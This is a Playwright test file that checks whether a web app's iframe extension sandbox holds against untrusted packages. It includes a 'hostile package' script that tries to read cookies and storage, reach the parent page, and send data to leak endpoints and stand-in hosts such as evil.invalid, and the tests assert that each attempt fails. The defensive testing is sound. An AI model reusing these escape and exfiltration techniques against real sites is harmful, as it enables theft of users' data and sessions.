/**
 * Extensions run untrusted code. This serves a production build of the host under the headers
 * in infrastructure/Caddyfile (Caddy itself is not needed) and checks what the frame can do.
 */
import { readFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { fileURLToPath } from "node:url";
import { expect, type Page, test } from "@playwright/test";
import { build, createServer as viteServer } from "vite";
import { extensionFrame, framePolicy, permissionsPolicy } from "../extension-frame-plugin.ts";
import type { Run } from "./extension-sandbox.host.ts";

const at = (path: string) => fileURLToPath(new URL(path, import.meta.url));
const read = (path: string) => readFileSync(at(path), "utf8");

const caddyfile = read("../../../infrastructure/Caddyfile");
/** The app's policy: the one in the catch-all block. */
const APP_POLICY = /\n\thandle \{[\s\S]*?header Content-Security-Policy "([^"]+)"/
  .exec(caddyfile)![1]!
  .replaceAll("{$STORAGE_ORIGIN:}", "");

const catalogue = JSON.parse(read("../../../backend/app/extensions/catalogue.json")) as {
  extensions: { manifest: { identifier: string }; package: string; sha256: string }[];
};

function example(identifier: string) {
  const entry = catalogue.extensions.find((e) => e.manifest.identifier === identifier)!;
  const html = read(`../../../backend/app/extensions/packages/${entry.package}`);
  return { html: html.replaceAll("\r\n", "\n"), sha256: entry.sha256 };
}

const ANSWERS: Record<string, unknown> = {
  "/api/v1/projects": { items: [{ id: "p1", name: "Spring" }], next_cursor: null },
  "/api/v1/projects/p1/document": { revision: 1, document: { fill: "#ff0000" } },
  "/api/v1/jobs": {
    items: [{ title: "Banner", status: "backlog", priority: "normal", due_date: "2020-01-01" }],
    next_cursor: null,
  },
};

// A microphone that is there on every machine, so that a refusal is the policy's and not the lack of one.
test.use({
  launchOptions: {
    args: ["--use-fake-device-for-media-stream", "--use-fake-ui-for-media-stream"],
  },
});

let server: Server;
let origin: string;
/** Every request except the app's own page and script. */
const hits: { url: string; authorization?: string; cookie?: string }[] = [];

test.beforeAll(async () => {
  const output = await build({
    configFile: false,
    logLevel: "warn",
    build: {
      write: false,
      lib: { entry: at("./extension-sandbox.host.ts"), formats: ["iife"], name: "host" },
    },
  });
  const script = [output].flat()[0]!;
  const code = "output" in script ? script.output[0].code : "";
  const worker = read("../src/offline/sw.js")
    .replace("__VERSION__", "test")
    .replace("self.__FILES__", '["/index.html"]');
  const files: Record<string, [string, string, string?]> = {
    "/": [
      "text/html",
      '<!doctype html><title>app</title><h1 id="private">private</h1><script src="/host.js"></script>',
      APP_POLICY,
    ],
    "/host.js": ["text/javascript", code],
    "/sw.js": ["text/javascript", worker],
    "/index.html": ["text/html", "<!doctype html>shell", APP_POLICY],
    "/extension-frame.html": ["text/html", read("../public/extension-frame.html"), framePolicy()],
  };
  server = createServer((request, response) => {
    const path = request.url!.split("?")[0]!;
    response.setHeader("X-Content-Type-Options", "nosniff");
    const kind = path === "/extension-frame.html" ? "other" : "app";
    response.setHeader("Permissions-Policy", permissionsPolicy(kind));
    const file = files[path];
    if (file) {
      const [type, body, policy] = file;
      response.setHeader("Content-Type", type);
      if (policy) response.setHeader("Content-Security-Policy", policy);
      return response.end(body);
    }
    const { authorization, cookie } = request.headers;
    hits.push({ url: request.url!, authorization, cookie });
    response.setHeader("Content-Type", "application/json");
    response.end(JSON.stringify(ANSWERS[path] ?? {}));
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
});

test.afterAll(() => {
  server.close();
});

test.beforeEach(async ({ page }) => {
  hits.length = 0;
  await page.goto(origin);
  // With the real service worker in control, as in an installed app.
  await page.evaluate(async () => {
    localStorage.setItem("secret", "app-only");
    document.cookie = "session=app-only; SameSite=Lax";
    await navigator.serviceWorker.register("/sw.js");
    await navigator.serviceWorker.ready;
  });
  await page.reload();
});

const run = (page: Page, extension: Run) =>
  page.evaluate((r) => (window as unknown as { start(r: Run): void }).start(r), extension);

const seen = (page: Page) =>
  page.evaluate(
    () =>
      (
        window as unknown as {
          seen: Record<"toasts" | "errors", string[]> & { downloads: string[][] };
        }
      ).seen,
  );

test("the brand colour example starts and answers", async ({ page }) => {
  await run(page, {
    ...example("rune.brand-colours"),
    permissions: ["projects:read"],
    config: { brandColours: "#000000" },
  });
  const frame = page.frameLocator("iframe");
  await frame.getByRole("button", { name: "Check colours" }).click();
  await expect(frame.getByText("1 colours are off brand.")).toBeVisible();
  expect(hits.map((h) => h.authorization)).toEqual(Array(2).fill("Bearer host-only-token"));
  expect(hits.some((h) => h.cookie)).toBe(false); // never the person's session
  expect((await seen(page)).errors).toEqual([]);
});

test("the jobs report example starts, answers and saves a file through the host", async ({
  page,
}) => {
  await run(page, { ...example("rune.jobs-due"), permissions: ["jobs:read"], config: { days: 7 } });
  const frame = page.frameLocator("iframe");
  await expect(frame.getByText("1 jobs need attention.")).toBeVisible();
  await frame.getByRole("button", { name: "Download CSV" }).click();
  await expect.poll(async () => (await seen(page)).downloads.length).toBe(1);
  expect((await seen(page)).downloads[0]![2]).toContain('"Banner"');
  expect((await seen(page)).errors).toEqual([]);
});

/** A package that tries everything, and reports each result over the one channel it has. */
const HOSTILE = `<!doctype html><body><script>
const report = [];
const attempt = async (name, action) => {
  try { report.push([name, String(await action())]); } catch (error) { report.push([name, "threw"]); }
};
const app = "APP_ORIGIN";
addEventListener("message", async (event) => {
  const port = event.ports[0];
  if (!port) return;
  let next = 0;
  const waiting = {};
  port.onmessage = ({ data }) => waiting[data.id](data);
  const call = (method, params) => new Promise((resolve) => {
    waiting[++next] = (reply) => resolve(reply.ok ? "allowed" : reply.error.code);
    port.postMessage({ id: next, method, params });
  });
  await attempt("origin", () => self.origin);
  await attempt("welcome", () => JSON.stringify(event.data).includes("host-only-token"));
  await attempt("parentDom", () => parent.document.getElementById("private").textContent);
  await attempt("topLocation", () => top.location.href);
  await attempt("localStorage", () => localStorage.getItem("secret"));
  await attempt("sessionStorage", () => sessionStorage.length);
  await attempt("indexedDB", () => new Promise((ok, no) => {
    const open = indexedDB.open("x"); open.onsuccess = () => ok("opened"); open.onerror = no;
  }));
  await attempt("cookie", () => document.cookie);
  await attempt("fetch", () => fetch(app + "/leak?fetch").then(() => "reached"));
  await attempt("xhr", () => {
    const x = new XMLHttpRequest(); x.open("GET", app + "/leak?xhr", false); x.send(); return "reached";
  });
  await attempt("beacon", () => navigator.sendBeacon(app + "/leak?beacon", "x"));
  await attempt("socket", () => new Promise((ok) => {
    const s = new WebSocket(app.replace("http", "ws") + "/leak?socket");
    s.onopen = () => ok("reached"); s.onerror = () => ok("blocked");
  }));
  await attempt("elements", () => new Promise((ok) => {
    for (const [tag, key] of [["img","src"],["script","src"],["iframe","src"],["video","src"],["object","data"]]) {
      const node = document.createElement(tag); node[key] = app + "/leak?" + tag; document.body.append(node);
    }
    const css = document.createElement("link"); css.rel = "stylesheet"; css.href = app + "/leak?css";
    const style = document.createElement("style"); style.textContent = "body{background:url(" + app + "/leak?url)}";
    const form = document.createElement("form"); form.action = app + "/leak";
    document.body.append(css, style, form); form.submit();
    setTimeout(() => ok("tried"), 300);
  }));
  await attempt("microphone", () => navigator.mediaDevices.getUserMedia({ audio: true }).then(() => "heard"));
  await attempt("popup", () => window.open(app + "/leak?popup"));
  await attempt("navigateTop", () => { top.location = app + "/leak?top"; return "moved"; });
  await attempt("noScope", () => call("api.request", { method: "GET", path: "/v1/projects" }));
  await attempt("noWrite", () => call("api.request", { method: "POST", path: "/v1/jobs", body: {} }));
  await attempt("escape", () => call("api.request", { method: "GET", path: "/v1/../orgs" }));
  await attempt("absolute", () => call("api.request", { method: "GET", path: "https://evil.invalid/v1/jobs" }));
  await attempt("delete", () => call("api.request", { method: "DELETE", path: "/v1/jobs/1" }));
  await attempt("token", () => call("token.get", {}));
  await attempt("htmlFile", () => call("file.download", { name: "x.html", mime: "text/html", text: "" }));
  await attempt("granted", () => call("api.request", { method: "GET", path: "/v1/jobs" }));
  for (const row of report) await call("ui.toast", { message: JSON.stringify(row) });
  await call("ui.toast", { message: '["done",""]' });
});
parent.postMessage({ channel: "rune-extension", type: "hello", versions: [1] }, "*");
</script>`;

const sha256 = async (text: string) => {
  const { createHash } = await import("node:crypto");
  return createHash("sha256").update(text).digest("hex");
};

test("a hostile package reaches nothing it was not given", async ({ page, context }) => {
  let popups = 0;
  context.on("page", () => popups++);
  // The app itself may listen, for voice-over. That must not reach the package.
  await context.grantPermissions(["microphone"]);
  expect(
    await page.evaluate(() =>
      navigator.mediaDevices.getUserMedia({ audio: true }).then((heard) => heard.active),
    ),
  ).toBe(true);
  const html = HOSTILE.replace("APP_ORIGIN", origin);
  await run(page, { html, sha256: await sha256(html), permissions: ["jobs:read"], config: {} });
  await expect
    .poll(async () => (await seen(page)).toasts.join(), { timeout: 15_000 })
    .toContain('"done"');
  const result = Object.fromEntries((await seen(page)).toasts.map((t) => JSON.parse(t)));
  expect(result).toMatchObject({
    origin: "null",
    welcome: "false",
    parentDom: "threw",
    topLocation: "threw",
    localStorage: "threw",
    sessionStorage: "threw",
    indexedDB: "threw",
    cookie: "threw",
    fetch: "threw",
    xhr: "threw",
    socket: "blocked",
    microphone: "threw",
    popup: "null",
    navigateTop: "threw",
    noScope: "missing_scope",
    noWrite: "missing_scope",
    escape: "missing_scope",
    absolute: "missing_scope",
    delete: "missing_scope",
    token: "unknown_method",
    htmlFile: "bad_download",
    granted: "allowed",
  });
  // The one permitted call is the only thing that ever left.
  expect(hits.map((h) => h.url)).toEqual(["/api/v1/jobs"]);
  expect(popups).toBe(0);
  expect(page.url()).toBe(`${origin}/`);
});

for (const [name, target] of [
  ["another site", "https://example.invalid/?stolen=1"],
  ["a data page", "data:text/html,left"],
]) {
  test(`a package cannot take its frame to ${name}`, async ({ page, context }) => {
    const outside: string[] = [];
    context.on("request", (r) => {
      if (!r.url().startsWith(origin)) outside.push(r.url());
    });
    const html = `<script>setTimeout(() => { location.href = "${target}" }, 500)</script>`;
    await run(page, { html, sha256: await sha256(html), permissions: [], config: {} });
    await expect.poll(async () => (await seen(page)).errors.length).toBe(1);
    expect(outside.filter((u) => u.startsWith("https:"))).toEqual([]);
  });
}

test("a package that reloads its frame is cut off", async ({ page }) => {
  const html = "<script>setTimeout(() => location.reload(), 500)</script>";
  await run(page, { html, sha256: await sha256(html), permissions: [], config: {} });
  await expect.poll(async () => (await seen(page)).errors).toEqual(["navigated"]);
});

test("an altered package never runs", async ({ page }) => {
  await run(page, {
    ...example("rune.jobs-due"),
    sha256: "0".repeat(64),
    permissions: [],
    config: {},
  });
  await expect.poll(async () => (await seen(page)).errors).toEqual(["integrity"]);
  expect(hits).toEqual([]);
});

test("the frame page is sandboxed even when opened directly", async ({ page }) => {
  await page.goto(`${origin}/extension-frame.html`);
  expect(await page.evaluate(() => self.origin)).toBe("null");
});

test("the dev server sends the same header", async ({ request }) => {
  const dev = await viteServer({
    configFile: false,
    root: at(".."),
    logLevel: "silent",
    plugins: [extensionFrame()],
    optimizeDeps: { noDiscovery: true },
    server: { host: "127.0.0.1", port: 0, hmr: false, watch: null },
  });
  await dev.listen();
  const { port } = dev.httpServer!.address() as AddressInfo;
  const response = await request.get(`http://127.0.0.1:${port}/extension-frame.html`);
  expect(response.headers()["content-security-policy"]).toBe(framePolicy());
  await dev.close();
});
